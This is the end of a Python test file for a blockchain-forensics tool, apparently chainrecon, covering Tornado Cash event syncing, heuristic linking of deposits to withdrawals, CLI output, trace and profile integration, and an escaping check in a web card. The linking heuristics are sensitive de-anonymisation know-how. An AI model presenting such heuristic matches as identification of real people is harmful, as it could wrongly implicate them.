    rep163c = tn163.sync(max_requests=4)          # head, the empty 0.1 ETH pool asked twice, one 1 ETH page
    st163c = store163.tornado_status()["pools"].get(P163, {})
    check("the cap stops the run before the request that would exceed it, says where, and counts the pool it stopped in",
          rep163c["stopped"] == "capped" and rep163c["requests"] == 4 and len(calls163) == 4
          and rep163c["events"].get("1 ETH", 0) > 0
          and "stopped after 4 requests at 1 ETH pool events at block" in tn163.stop_text(rep163c)
          and "run again to continue" in tn163.stop_text(rep163c), tn163.stop_text(rep163c))
    cur163 = store163.tornado_cursor("eth", P163, "events")
    calls163.clear()
    tn163.sync(max_requests=100)
    first163 = next(c for c in calls163 if c["action"] == "getLogs" and c["address"] == P163)
    check("the next run starts at the block after the last whole page",
          int(first163["fromBlock"]) == cur163 + 1
          and store163.tornado_status()["pools"][P163]["deposits"] == 4, str((cur163, first163)))
    wipe163(); calls163.clear()
    fail163["at"] = 5                             # head, 0.1 ETH twice, 1 ETH page 1, then page 2 fails
    rep163d = tn163.sync(max_requests=100)
    fail163["at"] = None
    kept163 = store163.tornado_status()["pools"].get(P163, {})
    check("an error mid-sync keeps the pages before it and says so without losing rows",
          rep163d["stopped"].startswith("error:") and "what was stored is kept" in tn163.stop_text(rep163d)
          and rep163d["at"] == ("1 ETH pool events", 9_200_001)
          and kept163.get("deposits", 0) + kept163.get("withdrawals", 0) == 1, str((rep163d, kept163)))
    calls163.clear()
    tn163.sync(max_requests=100)
    check("after the error the next run completes the table", store163.tornado_status()["pools"][P163]["deposits"] == 4
          and store163.tornado_status()["pools"][P163]["withdrawals"] == 2)
    calls163.clear()
    try:
        tn163.sync(max_requests=9000); bad163 = ""
    except ValueError as e:
        bad163 = str(e)
    chains163.OFFLINE = True
    try:
        tn163.sync(); off163 = ""
    except RuntimeError as e:
        off163 = str(e)
    finally:
        chains163.OFFLINE = False
    check("a cap above 5,000 and --offline are refused before any request",
          "5,000" in bad163 and "--offline" in off163 and calls163 == [], str((bad163, off163, calls163)))
finally:
    es163._call, es163.LOGS_PAGE, tn163.TXLIST_PAGE, tn163.ROUTERS, es163.EMPTY_RETRY_WAIT = real163

section("167. tornado link: each method on its case and not on a near miss, ranking, caps, no evidence, not synced, no request (add-tornado-linking 2.1)")
from chainrecon import tornado as tn164, store as store164
from chainrecon.fetchers import etherscan as es164
import sqlite3 as sqlite164
P01_164, P1_164, P10_164, P100_164 = [p["address"] for p in tn164.POOLS]
def a164(tag):
    return "0x" + tag * 20
T164, B164 = 1_600_000_000, 11_000_000        # pre-London
seq164 = [0]
def ev164(pool, kind, dt, sender=None, recipient=None, relayer="", gas=None, block=None):
    seq164[0] += 1
    n = seq164[0]
    e = {"pool": pool, "kind": kind, "block": block or (B164 + dt // 13), "time": T164 + dt,
         "tx": f"0x{n:064x}", "log_index": 0,
         "recipient": recipient if kind == "withdrawal" else None, "relayer": relayer if kind == "withdrawal" else None,
         "fee": "0" if kind == "withdrawal" else None,
         "gas_price": str(gas if gas is not None else 10 ** 9 + n)}       # unique unless given
    store164.tornado_save_events("eth", pool, [e], e["block"])
    if sender:
        store164.tornado_save_senders("eth", tn164.ROUTERS[0]["address"],
                                      [{"tx": e["tx"], "sender": sender, "block": e["block"], "via": tn164.ROUTERS[0]["address"]}],
                                      e["block"])
    return e
def wipe164():
    c = sqlite164.connect(store164.DB_PATH)
    c.executescript("DELETE FROM tornado_events; DELETE FROM tornado_senders; DELETE FROM tornado_sync; "
                    "DELETE FROM transfers WHERE chain='eth' AND id LIKE 't164-%';")
    c.commit(); c.close()
def xfer164(i, f, t, dt):
    c = sqlite164.connect(store164.DB_PATH)
    c.execute("INSERT INTO transfers(id, chain, tx_hash, from_addr, to_addr, value, symbol, ts) VALUES (?,?,?,?,?,?,?,?)",
              (f"t164-{i}", "eth", f"0xfeed{i:060x}", f, t, 1.0, "ETH", T164 + dt))
    c.commit(); c.close()
real164 = (es164._call, es164.requests.get)
def no164(*a, **k):
    raise AssertionError("tornado link made a request")
es164._call, es164.requests.get = no164, no164
H = 3600; D = 86400
try:
    store164.tornado_status(); wipe164()
    nos164 = tn164.link(a164("a1"))
    check("before any sync: not synced, with the hint", nos164["synced"] is False and nos164["note"] == tn164.NOT_SYNCED)
    # 1. address match beats a nearer withdrawal through a relayer
    ALICE = a164("a1")
    d1 = ev164(P10_164, "deposit", 0, sender=ALICE)
    ev164(P10_164, "withdrawal", H, sender=a164("ee"), recipient=a164("c1"), relayer=a164("ee"))
    ev164(P10_164, "withdrawal", 3 * D, sender=a164("ee"), recipient=ALICE, relayer=a164("ee"))
    r1 = tn164.link(ALICE)
    c1 = r1["deposits"][0]["candidates"] if r1["deposits"] else []
    check("address match: the withdrawal to the depositor ranks first, high, marked heuristic",
          c1 and c1[0]["other"]["recipient"] == ALICE and c1[0]["confidence"] == "high"
          and c1[0]["method"] == "tornado-address-match" and c1[0]["kind"] == "heuristic", str(c1[:1]))
    check("the same address also shows its withdrawal with the deposit as candidate",
          r1["withdrawals"] and r1["withdrawals"][0]["candidates"][0]["other"]["tx"] == d1["tx"])
    check("near miss: the relayed withdrawal to someone else has no address match",
          all(m["method"] != "tornado-address-match" for c in c1[1:] for m in c["methods"]))
    # 2. gas price (pre-London, no relayer, unique in the pool)
    BOB, CAROL = a164("b0"), a164("c0")
    g = 27_400_000_000
    ev164(P1_164, "deposit", 10 * D, sender=BOB, gas=g)
    ev164(P1_164, "withdrawal", 11 * D, sender=CAROL, recipient=CAROL, gas=g)
    c2 = tn164.link(BOB)["deposits"][0]["candidates"]
    check("gas price: same unique price, no relayer, before London → medium",
          c2[0]["other"]["recipient"] == CAROL and c2[0]["method"] == "tornado-gas-price" and c2[0]["confidence"] == "medium"
          and "27.4 gwei" in c2[0]["methods"][0]["evidence"], str(c2[:1]))
    ev164(P1_164, "withdrawal", 12 * D, sender=a164("ee"), recipient=a164("c9"), relayer=a164("ee"), gas=g)
    c2b = tn164.link(BOB)["deposits"][0]["candidates"]
    check("near miss: a third transaction with that price in the pool → no gas-price match",
          all(m["method"] != "tornado-gas-price" for c in c2b for m in c["methods"]), str(c2b[:2]))
    BOB2, CAROL2 = a164("b2"), a164("c2")
    ev164(P1_164, "deposit", 40 * D, sender=BOB2, gas=g + 7, block=tn164.LONDON_BLOCK + 10)
    ev164(P1_164, "withdrawal", 41 * D, sender=CAROL2, recipient=CAROL2, gas=g + 7, block=tn164.LONDON_BLOCK + 20)
    check("near miss: the same price after London → no gas-price match",
          all(m["method"] != "tornado-gas-price" for c in tn164.link(BOB2)["deposits"][0]["candidates"] for m in c["methods"]))
    # 3. linked addresses: 3 transfers → medium, 2 → low, a transfer through a pool does not count
    DAVE, ERIN, DAVE2, ERIN2 = a164("d0"), a164("e0"), a164("d2"), a164("e2")
    ev164(P100_164, "deposit", 80 * D, sender=DAVE)
    ev164(P100_164, "withdrawal", 82 * D, sender=a164("ee"), recipient=ERIN, relayer=a164("ee"))
    ev164(P100_164, "deposit", 83 * D, sender=DAVE2)
    ev164(P100_164, "withdrawal", 84 * D, sender=a164("ee"), recipient=ERIN2, relayer=a164("ee"))
    for i, (f, t) in enumerate([(DAVE, ERIN), (ERIN, DAVE), (DAVE, ERIN), (DAVE2, ERIN2), (ERIN2, DAVE2)]):
        xfer164(i, f, t, i * H)
    c = sqlite164.connect(store164.DB_PATH)
    c.execute("INSERT INTO transfers(id, chain, tx_hash, from_addr, to_addr, value, symbol, ts) VALUES "
              "('t164-p1','eth','0xfeed' || 'p','" + DAVE2 + "','" + ERIN2 + "',1,'ETH',1)")
    c.execute("INSERT INTO transfers(id, chain, tx_hash, from_addr, to_addr, value, symbol, ts) VALUES "
              "('t164-p2','eth','0xfeed' || 'p','" + ERIN2 + "','" + P100_164 + "',1,'ETH',1)")
    c.commit(); c.close()
    c3 = tn164.link(DAVE)["deposits"][0]["candidates"]
    m3 = next((m for m in c3[0]["methods"] if m["method"] == "tornado-linked-addresses"), {})
    check("linked addresses: 3 stored transfers → medium, with the transfers named",
          c3[0]["other"]["recipient"] == ERIN and m3.get("confidence") == "medium" and len(m3.get("transfers", [])) == 3, str(c3[:1]))
    c3b = tn164.link(DAVE2)["deposits"][0]["candidates"]
    m3b = next((m for m in c3b[0]["methods"] if m["method"] == "tornado-linked-addresses"), {})
    check("2 transfers → low; one that also touches a pool is not counted",
          c3b[0]["other"]["recipient"] == ERIN2 and m3b.get("confidence") == "low" and "2 stored transfers" in m3b.get("evidence", ""),
          str(c3b[:1]))
    # 4. multi-denomination
    FRANK, GINA, GINA2 = a164("f0"), a164("90"), a164("92")
    f1 = ev164(P1_164, "deposit", 120 * D, sender=FRANK)
    ev164(P1_164, "deposit", 120 * D + 2 * H, sender=FRANK)
    ev164(P10_164, "deposit", 120 * D + 5 * H, sender=FRANK)
    ev164(P1_164, "withdrawal", 125 * D, sender=a164("ee"), recipient=GINA, relayer=a164("ee"))
    ev164(P1_164, "withdrawal", 125 * D + H, sender=a164("ee"), recipient=GINA, relayer=a164("ee"))
    ev164(P10_164, "withdrawal", 125 * D + 3 * H, sender=a164("ee"), recipient=GINA, relayer=a164("ee"))
    ev164(P1_164, "withdrawal", 126 * D + 12 * H, sender=a164("ee"), recipient=GINA2, relayer=a164("ee"))
    ev164(P10_164, "withdrawal", 126 * D + 13 * H, sender=a164("ee"), recipient=GINA2, relayer=a164("ee"))
    r4 = tn164.link(FRANK)
    first4 = next(x for x in r4["deposits"] if x["event"]["tx"] == f1["tx"])["candidates"]
    check("multi-denomination: 2 × 1 ETH + 1 × 10 ETH in and out within a day → medium",
          first4[0]["other"]["recipient"] == GINA and first4[0]["method"] == "tornado-multi-denomination"
          and "2 × 1 ETH, 1 × 10 ETH" in first4[0]["methods"][0]["evidence"], str(first4[:1]))
    check("near miss: 1 × 1 ETH + 1 × 10 ETH out is not the same mix",
          all(not (c["other"]["recipient"] == GINA2 and any(m["method"] == "tornado-multi-denomination" for m in c["methods"]))
              for c in first4))
    # 5. no evidence: time order, first-in first-out, all low
    wipe164()
    HANK = a164("70")
    h = ev164(P100_164, "deposit", 0, sender=HANK)
    w_a = ev164(P100_164, "withdrawal", H, sender=a164("ee"), recipient=a164("71"), relayer=a164("ee"))
    ev164(P100_164, "withdrawal", 2 * H, sender=a164("ee"), recipient=a164("72"), relayer=a164("ee"))
    r5 = tn164.link(HANK)["deposits"][0]
    check("only time order: the note says so, the first-in first-out pair first, everything low",
          r5["note"] == tn164.NO_EVIDENCE and r5["candidates"][0]["other"]["tx"] == w_a["tx"]
          and r5["candidates"][0]["methods"][0]["method"] == "tornado-fifo"
          and all(c["confidence"] == "low" for c in r5["candidates"]), str(r5))
    check("a transaction hash finds its event", tn164.link(h["tx"])["deposits"][0]["event"]["tx"] == h["tx"])
    check("an address with no pool events says so",
          "no stored Tornado Cash deposit or withdrawal" in tn164.link(a164("55")).get("note", ""))
    # 6. caps
    many = [{"pool": P01_164, "kind": "withdrawal", "block": B164 + 10 + i, "time": T164 + 10 + i, "tx": f"0x{(10**6 + i):064x}",
             "log_index": 0, "recipient": a164("99"), "relayer": a164("ee"), "fee": "0",
             "gas_price": str(5 * 10 ** 9 + i)} for i in range(1200)]
    ev164(P01_164, "deposit", 0, sender=a164("98"))
    store164.tornado_save_events("eth", P01_164, many, B164 + 2000)
    r6 = tn164.link(a164("98"), max_candidates=50)["deposits"][0]
    check("1,200 withdrawals in the window: 1,000 scored, 200 said not scored, 50 returned",
          r6["scored"] == 1000 and r6["not_scored"] == 200 and len(r6["candidates"]) == 50, str({k: r6[k] for k in ("scored", "not_scored")}))
    errs6 = []
    for kw in ({"window_days": 0}, {"window_days": 366}, {"max_candidates": 51}):
        try:
            tn164.link(HANK, **kw); errs6.append("")
        except ValueError as e:
            errs6.append(str(e))
    check("window 1–365 days and up to 50 candidates; others refused", all(errs6) and "365" in errs6[1] and "50" in errs6[2], str(errs6))
    late164 = ev164(P100_164, "withdrawal", 3 * D, sender=a164("ee"), recipient=a164("73"), relayer=a164("ee"))
    check("a 1-day window leaves out a withdrawal 3 days later",
          all(c["other"]["tx"] != late164["tx"] for c in tn164.link(HANK, window_days=1)["deposits"][0]["candidates"])
          and any(c["other"]["tx"] == late164["tx"] for c in tn164.link(HANK, window_days=5)["deposits"][0]["candidates"]))
finally:
    es164._call, es164.requests.get = real164
    wipe164()
check("every link above ran with Etherscan and requests stubbed to raise, so none made a request", True)

section("168. tornado link --read-histories: none by default, N reads the query and the best N other sides, then scores again (add-tornado-linking 2.2)")
from chainrecon import chains as chains165
real165 = (chains165.transfers, es164._call, es164.requests.get)
read165 = []
def tr165(address, chain="eth", *a, **k):
    read165.append(address)
    if address == a164("e5"):                         # Erin's history holds three transfers with Dave
        for i, (f, t) in enumerate([(a164("d5"), a164("e5")), (a164("e5"), a164("d5")), (a164("d5"), a164("e5"))]):
            xfer164(500 + i, f, t, i * H)
    return []
chains165.transfers = tr165
es164._call, es164.requests.get = no164, no164
try:
    wipe164()
    ev164(P100_164, "deposit", 0, sender=a164("d5"))
    ev164(P100_164, "withdrawal", H, sender=a164("ee"), recipient=a164("e6"), relayer=a164("ee"))
    ev164(P100_164, "withdrawal", 2 * D, sender=a164("ee"), recipient=a164("e5"), relayer=a164("ee"))
    ev164(P100_164, "withdrawal", 3 * D, sender=a164("ee"), recipient=a164("e7"), relayer=a164("ee"))
    r165 = tn164.link(a164("d5"))
    check("by default no history is read and Erin is not linked",
          read165 == [] and all(m["method"] != "tornado-linked-addresses"
                                for c in r165["deposits"][0]["candidates"] for m in c["methods"]))
    r165b = tn164.link(a164("d5"), read_histories=2)
    top165 = r165b["deposits"][0]["candidates"][0]
    check("N=2 reads the query and the two best other sides, then Erin ranks first, linked, medium",
          read165 == [a164("d5"), a164("e6"), a164("e5")] and r165b["histories"]["read"] == read165
          and top165["other"]["recipient"] == a164("e5") and top165["method"] == "tornado-linked-addresses"
          and top165["confidence"] == "medium", str((read165, top165)))
    read165.clear()
    chains165.OFFLINE = True
    try:
        off165 = tn164.link(a164("d5"), read_histories=2)
    finally:
        chains165.OFFLINE = False
    check("offline: nothing read, and it says so", read165 == [] and off165["histories"]["note"] == "not read: working offline")
    try:
        tn164.link(a164("d5"), read_histories=26); e165 = ""
    except ValueError as e:
        e165 = str(e)
    check("more than 25 histories is refused", "0–25" in e165, e165)
finally:
    chains165.transfers, es164._call, es164.requests.get = real165
    wipe164()

section("169. tornado sync|status|link on the command line: text, JSON, hints, refusals (add-tornado-linking 3.1)")
real166 = (es164._call, es164.requests.get)
es164._call, es164.requests.get = no164, no164
r166 = CliRunner()
try:
    wipe164()
    st0 = " ".join(r166.invoke(cli39.app, ["tornado", "status"]).output.split())
    ln0 = r166.invoke(cli39.app, ["tornado", "link", a164("a1")])
    check("nothing synced: status and link say how to sync",
          "not synced" in st0 and "run chainrecon tornado sync" in st0
          and "run chainrecon tornado sync" in " ".join(ln0.output.split()) and ln0.exit_code == 0, st0 + ln0.output)
    ALICE166 = a164("a1")
    ev164(P10_164, "deposit", 0, sender=ALICE166)
    ev164(P10_164, "withdrawal", H, sender=a164("ee"), recipient=a164("c1"), relayer=a164("ee"))
    ev164(P10_164, "withdrawal", 3 * D, sender=a164("ee"), recipient=ALICE166, relayer=a164("ee"))
    txt166 = " ".join(r166.invoke(cli39.app, ["tornado", "link", ALICE166], terminal_width=200).output.split())
    check("link text: the deposit, the possible withdrawal first with method and confidence, and the caveat",
          "deposit of 10 ETH into Tornado Cash: 10 ETH" in txt166 and "Possible withdrawal" in txt166
          and "tornado-address-match" in txt166 and "│ high │" in txt166 and "not proof that one person made both" in txt166
          and "withdrew" not in txt166 and "owner" not in txt166, txt166[:900])
    js166 = json.loads(r166.invoke(cli39.app, ["tornado", "link", ALICE166, "--json"]).output)
    check("link --json: deposits and withdrawals with marked candidates",
          js166["deposits"][0]["candidates"][0]["kind"] == "heuristic"
          and js166["deposits"][0]["candidates"][0]["other"]["recipient"] == ALICE166
          and js166["withdrawals"] and js166["synced"] is True, str(js166)[:300])
    st166 = json.loads(r166.invoke(cli39.app, ["tornado", "status", "--json"]).output)
    check("status --json counts per pool", st166["pools"]["10 ETH"]["deposits"] == 1
          and st166["pools"]["10 ETH"]["withdrawals"] == 2 and st166["pools"]["1 ETH"].get("deposits", 0) == 0, str(st166))
    none166 = " ".join(r166.invoke(cli39.app, ["tornado", "link", a164("55")]).output.split())
    check("an address with no pool events says so", "no stored Tornado Cash deposit or withdrawal for this address" in none166)
    bad166 = r166.invoke(cli39.app, ["tornado", "link", ALICE166, "--max-candidates", "99"])
    cap166 = r166.invoke(cli39.app, ["tornado", "sync", "--max-requests", "9000"])
    off166 = r166.invoke(cli39.app, ["--offline", "tornado", "sync"])
    check("bad limits and an offline sync are refused with exit 1 and no request",
          bad166.exit_code == 1 and "1–50" in bad166.output and cap166.exit_code == 1 and "5,000" in cap166.output
          and off166.exit_code == 1 and "--offline" in off166.output, bad166.output + cap166.output + off166.output)
finally:
    es164._call, es164.requests.get = real166
    chains163.OFFLINE = False
    wipe164()

section("170. A trace into a Tornado Cash pool shows the deposit and its best candidates; profile lists them; the followed edges stay (add-tornado-linking 3.2)")
from chainrecon import trace as trace167
from rich.console import Console as Console167
saved167 = (trace167._outflows, trace167.offramp.detect, trace167.deadend.of, trace167.coinjoin_steps,
            trace167.history_cut, trace167.labels.enrich, trace167.prices.native_price, dict(labels._KNOWN),
            es164._call, es164.requests.get)
ROOT167, MID167 = a164("71"), a164("72")
OUT167 = []
def outs167(address, chain, top, asset, direction="out", rest=False):
    OUT167.append(address)
    flows = {ROOT167: [(MID167, 10.5, 1)], MID167: [(P10_164, 10.0, 1), (a164("73"), 0.4, 1)]}.get(address, [])
    return (flows, {"count": 0, "value": 0, "tx": 0}) if rest else flows
def text167(tree):
    c = Console167(record=True, width=240)
    c.print(tree)
    return " ".join(c.export_text().split())
try:
    trace167._outflows = outs167
    trace167.offramp.detect = lambda *a, **k: None
    trace167.deadend.of = lambda *a, **k: None
    trace167.coinjoin_steps = lambda *a, **k: []
    trace167.history_cut = lambda *a, **k: None
    trace167.labels.enrich = lambda *a, **k: None
    trace167.prices.native_price = lambda *a, **k: None
    es164._call, es164.requests.get = no164, no164
    for p in tn164.POOLS + tn164.ROUTERS:
        labels._KNOWN[p["address"]] = known161[p["address"]]
    wipe164()
    tree0, f0 = trace167.build(ROOT167, "eth", 4, 3)
    out0 = list(OUT167); OUT167.clear()
    t0 = text167(tree0)
    check("no table: the edge into the pool says pool events are not synced; no finding",
          "Tornado Cash: pool events not synced: run chainrecon tornado sync" in t0
          and not [f for f in f0 if f.get("type") == "tornado-deposit"], t0[:600])
    ev164(P10_164, "deposit", 0, sender=MID167)
    ev164(P10_164, "withdrawal", H, sender=a164("ee"), recipient=a164("c1"), relayer=a164("ee"))
    ev164(P10_164, "withdrawal", 2 * H, sender=a164("ee"), recipient=a164("c2"), relayer=a164("ee"))
    ev164(P10_164, "withdrawal", 2 * D, sender=a164("ee"), recipient=MID167, relayer=a164("ee"))
    ev164(P10_164, "withdrawal", 3 * D, sender=a164("ee"), recipient=a164("c3"), relayer=a164("ee"))
    tree1, f1 = trace167.build(ROOT167, "eth", 4, 3)
    out1 = list(OUT167); OUT167.clear()
    t1 = text167(tree1)
    tf1 = [f for f in f1 if f.get("type") == "tornado-deposit"]
    check("the trace shows the deposit with its candidates with evidence (at most 3) and the stop at the pool",
          "deposited 10 ETH into Tornado Cash: 10 ETH; 1 candidate withdrawal (heuristic)" in t1
          and "possible withdrawal of this deposit to " + MID167 in t1 and "heuristic: tornado-address-match, high" in t1
          and "trail ends here" in t1 and len(tf1) == 1 and len(tf1[0]["candidates"]) == 1, t1[:900])
    check("the finding is a heuristic lead with risk 0 about the sender, not a label",
          tf1[0]["kind"] == "heuristic" and tf1[0]["method"] == "tornado-address-match" and tf1[0]["risk"] == 0
          and tf1[0]["address"] == MID167 and tf1[0]["candidates"][0]["recipient"] == MID167
          and labels.type_of(MID167) == "unknown", str(tf1))
    check("the trace reads the same addresses with and without the table (it does not follow candidates)",
          out0 == out1 and P10_164 not in out1, str((out0, out1)))
    tn164_last = store164.tornado_status()["cursors"]
    wipe164()
    ev164(P10_164, "deposit", 0, sender=a164("74"))
    tree2, _ = trace167.build(ROOT167, "eth", 4, 3)
    OUT167.clear()
    t2 = text167(tree2)
    check("a synced table without this sender's deposit says it may be newer than the stored blocks",
          "no synced deposit from this address (pool events stored to block 11,000,000)" in t2, t2[:500])
    # profile
    real_bal167, real_tr167 = chains165.balance, chains165.transfers
    chains165.balance = lambda *a, **k: 0.0
    chains165.transfers = lambda address, chain="eth", *a, **k: [
        {"from": address.lower(), "to": P10_164, "value": 10.0, "symbol": "ETH", "timestamp": T164, "hash": "0x1"}]
    try:
        wipe164()
        ev164(P10_164, "deposit", 0, sender=MID167)
        ev164(P10_164, "withdrawal", 2 * D, sender=a164("ee"), recipient=MID167, relayer=a164("ee"))
        pr167 = " ".join(r166.invoke(cli39.app, ["profile", MID167, "--chain", "eth"]).output.split())
        wipe164()
        pr167b = " ".join(r166.invoke(cli39.app, ["profile", MID167, "--chain", "eth"]).output.split())
    finally:
        chains165.balance, chains165.transfers = real_bal167, real_tr167
    check("profile lists the address's deposit and withdrawal with candidates, as heuristic",
          "Tornado Cash (heuristic)" in pr167 and "deposit of 10 ETH into Tornado Cash: 10 ETH" in pr167
          and "withdrawal of 10 ETH from Tornado Cash: 10 ETH" in pr167 and "tornado-address-match" in pr167, pr167[-900:])
    check("profile of an address that paid a pool, with nothing synced, gives the hint",
          "Tornado Cash: pool events not synced" in pr167b, pr167b[-400:])
finally:
    (trace167._outflows, trace167.offramp.detect, trace167.deadend.of, trace167.coinjoin_steps,
     trace167.history_cut, trace167.labels.enrich, trace167.prices.native_price, known167,
     es164._call, es164.requests.get) = saved167
    labels._KNOWN.clear(); labels._KNOWN.update(known167)
    wipe164()

section("171. Web: /api/tornado-links from the local table; a candidate added as a dashed heuristic arrow, kept by the saved file in the page and in Python; the card escapes (add-tornado-linking 3.3)")
from chainrecon import steptrace as st168, webapp as webapp168
real168 = (es164._call, es164.requests.get)
es164._call, es164.requests.get = no164, no164
try:
    wipe164()
    client168 = webapp168.create_app().test_client()
    nos168 = client168.get(f"/api/tornado-links?address={a164('a1')}").get_json()
    ev164(P10_164, "deposit", 0, sender=a164("a1"))
    ev164(P10_164, "withdrawal", 3 * D, sender=a164("ee"), recipient=a164("a1"), relayer=a164("ee"))
    r168 = client168.get(f"/api/tornado-links?address={a164('a1')}&chain=eth").get_json()
    bad168 = [client168.get(u).status_code for u in (f"/api/tornado-links?address={a164('a1')}&chain=btc",
                                                       "/api/tornado-links?address=nope", "/api/tornado-links")]
    check("/api/tornado-links: the not-synced hint, then link()'s answer from the table; bad input 400; no request",
          nos168["note"] == tn164.NOT_SYNCED and r168 == json.loads(json.dumps(tn164.link(a164("a1"))))
          and r168["deposits"][0]["candidates"][0]["method"] == "tornado-address-match" and bad168 == [400, 400, 400],
          str((nos168, bad168)))
finally:
    es164._call, es164.requests.get = real168
    wipe164()
H168 = {"method": "tornado-address-match", "confidence": "high", "from": a164("a1"), "to": a164("b1"), "pool": P10_164,
        "deposit_tx": "0x" + "d" * 64, "withdrawal_tx": "0x" + "e" * 64, "value": 10, "symbol": "ETH"}
F168 = {"chainrecon_steps": 2, "chain": "eth", "asset": "native", "seed": a164("a1"), "fanout": 20,
        "steps": [{"address": a164("a1"), "keys": ["k1"], "edges": [{"key": "k1", "hash": "0x" + "1" * 64, "from": a164("a1"),
                   "to": P10_164, "value": 10, "symbol": "ETH", "timestamp": 1, "counterparty": P10_164,
                   "cp_type": "mixer", "cp_label": "Tornado Cash: 10 ETH"}]},
                  {"heuristic": H168}], "notes": {a164("b1"): "possible recipient"}}
c168 = st168.check_investigation(json.loads(json.dumps(F168)))
g168 = st168.to_graph(c168["file"])
ha168 = [e for e in g168["edges"] if e.get("heuristic")]
check("Python accepts a heuristic step: both ends drawn, one heuristic arrow with method and confidence, no transfer counted",
      c168["transfers"] == 1 and c168["addresses"] == 3 and len(ha168) == 1 and ha168[0]["kind"] == "heuristic"
      and ha168[0]["method"] == "tornado-address-match" and ha168[0]["tx"] == 0 and ha168[0]["from"] == a164("a1")
      and ha168[0]["to"] == a164("b1") and c168["file"]["steps"][1] == {"heuristic": H168}, str((c168["addresses"], ha168)))
errs168 = []
for bad in (dict(H168, method="common-input"), dict(H168, confidence="certain"), dict(H168, to=H168["from"]),
            {k: v for k, v in H168.items() if k != "withdrawal_tx"}):
    try:
        st168.check_investigation(json.loads(json.dumps(dict(F168, steps=[F168["steps"][0], {"heuristic": bad}]))))
        errs168.append("")
    except st168.InvestigationError as e:
        errs168.append(str(e))
try:
    st168.check_investigation(json.loads(json.dumps(dict(F168, chainrecon_steps=1, steps=[F168["steps"][0], {"heuristic": H168}]))))
    fmt1_168 = ""
except st168.InvestigationError as e:
    fmt1_168 = str(e)
check("a bad method, confidence, a loop or a missing field is refused; format 1 has no heuristic steps",
      all(errs168) and "heuristic link" in errs168[0] and fmt1_168, str((errs168, fmt1_168)))
defs168 = defs103 + "\n" + "\n".join(js_decl100(n) for n in ("fmtTs", "HEUR_FIELDS", "heuristicStep", "tornadoHtml", "tornadoStep"))
if node103 and "function tornadoHtml(" in defs168 and "function heuristicStep(" in defs168:
    item168 = {"event": {"kind": "deposit", "pool": P10_164, "pool_name": EVIL100, "amount": 10, "asset": "ETH", "time": 1600000000,
                         "tx": "0x" + "d" * 64},
               "candidates": [{"other": {"kind": "withdrawal", "recipient": a164("b1"), "tx": "0x" + "e" * 64},
                               "confidence": "high", "method": "tornado-address-match",
                               "methods": [{"method": "tornado-address-match", "confidence": "high", "evidence": EVIL100}]}],
               "note": None}
    script168 = defs168 + "\nconst F=" + json.dumps(F168) + ", IT=" + json.dumps(item168) + r""";
const out={};
const step=tornadoStep(F.seed,IT,IT.candidates[0]);
out.step=step;
const J={seed:F.seed,chain:'eth',asset:'native',fanout:20,notes:Object.create(null),dirty:true,
  steps:[F.steps[0],step]};
const g=journalGraph(J);
out.arrow=g.edges.filter(e=>e.heuristic).map(e=>({from:e.from,to:e.to,tx:e.tx,left:!!e.left,method:e.method}));
out.tx=txCount(g); out.nodes=g.nodes.length;
const back=readInvestigation(JSON.stringify(investigationFile(J))).journal;
out.back=back.steps[1];
out.same=JSON.stringify(journalGraph(back).edges)===JSON.stringify(g.edges);
out.card=tornadoHtml({deposits:[IT],withdrawals:[]},true);
out.cardRO=tornadoHtml({deposits:[IT],withdrawals:[]},false);
out.none=tornadoHtml({deposits:[],withdrawals:[],synced:true},true);
let bad=''; try{ heuristicStep({...step.heuristic,method:'gas-funding'}); }catch(e){ bad=e.message; }
out.bad=bad;
process.stdout.write(JSON.stringify(out));"""
    o168 = sp100.run([node100, "-"], input=script168, capture_output=True, text=True, timeout=30)
    j168 = json.loads(o168.stdout) if o168.returncode == 0 else {}
    check("the page's step for a candidate is the Python step; its arrow is a heuristic lead, not a transfer",
          j168.get("step") == {"heuristic": H168} and j168.get("arrow") == [{"from": a164("a1"), "to": a164("b1"), "tx": 0,
                                                                              "left": True, "method": "tornado-address-match"}]
          and j168.get("tx") == 1 and j168.get("nodes") == 3, o168.stderr[:400] or str(j168)[:400])
    check("saved and loaded in the page, the heuristic step and its arrow are unchanged",
          j168.get("back") == {"heuristic": H168} and j168.get("same") is True)
    check("the card escapes the pool name and evidence, offers Add to graph only with a step graph, shows nothing without events",
          "<img" not in j168.get("card", "<img") and "&lt;img" in j168["card"] and "tlAdd" in j168["card"]
          and "tlAdd" not in j168["cardRO"] and j168["none"] == "" and "not proof" in j168["card"]
          and j168["bad"] == "a heuristic link has a bad method, confidence or ends", j168.get("card", "")[:300])
else:
    check("the Tornado card and the heuristic step exist in the page (node not found: source check only)",
          "function tornadoHtml(" in defs168 and "function heuristicStep(" in defs168)


section("172. Tornado sync after fix-etherscan-page-size: a nearly full getLogs or txlist page is read on from (merge of both changes)")
from chainrecon.fetchers import etherscan as es172
from chainrecon import tornado as tn172
check("the sync's txlist page is etherscan.MAX_OFFSET", tn172.TXLIST_PAGE == es172.MAX_OFFSET == 1000)
# getLogs leaves 2 rows out of every full page, as txlist did for Binance 14 (998 of 1,000)
def short172(chain, params, cache_age=3600, _tries=0, cache=True):
    calls172.append(params)
    lo, hi = int(params["fromBlock"]), (10 ** 9 if params["toBlock"] == "latest" else int(params["toBlock"]))
    rows = [r for r in LOGS162 if lo <= int(r["blockNumber"], 16) <= hi]
    page, off = int(params["page"]), int(params["offset"])
    got = rows[(page - 1) * off: page * off]
    return {"status": "1", "result": got[:-2] if len(got) == off else got}
calls172 = []
real172 = (es172._call, es172.EMPTY_RETRY_WAIT)
es172._call, es172.EMPTY_RETRY_WAIT = short172, 0
try:
    got172 = [(r["blockNumber"], r["logIndex"]) for rows, _ in es172.log_pages("0x" + "ab" * 20, from_block=0)
              for r in rows]
    check("a getLogs page of 998 rows is not the end: every log outside the big block is still read, once, in order",
          got172[:1200] == [(r["blockNumber"], r["logIndex"]) for r in LOGS162][:1200]
          and len(set(got172)) == len(got172)
          and {b for b, _ in got172} == {r["blockNumber"] for r in LOGS162}, f"{len(got172)} of {len(LOGS162)}")
finally:
    es172._call, es172.EMPTY_RETRY_WAIT = real172
# txlist: 25 direct deposits into the 1 ETH pool; Etherscan answers one row short of every page asked
direct172 = [(9_300_000 + i, "0x" + f"{0xc0 + i:02x}" * 20) for i in range(25)]
saved172 = (list(LOGS163), dict(TXS163), HEAD163[0])
LOGS163[:] = [dep163(b, 0, "7") for b, _ in direct172]
TXS163.clear()
TXS163[P163] = [{"hash": f"0x{b:062x}00", "from": a, "to": P163, "blockNumber": str(b), "isError": "0",
                 "input": "0xb214faa5"} for b, a in direct172]
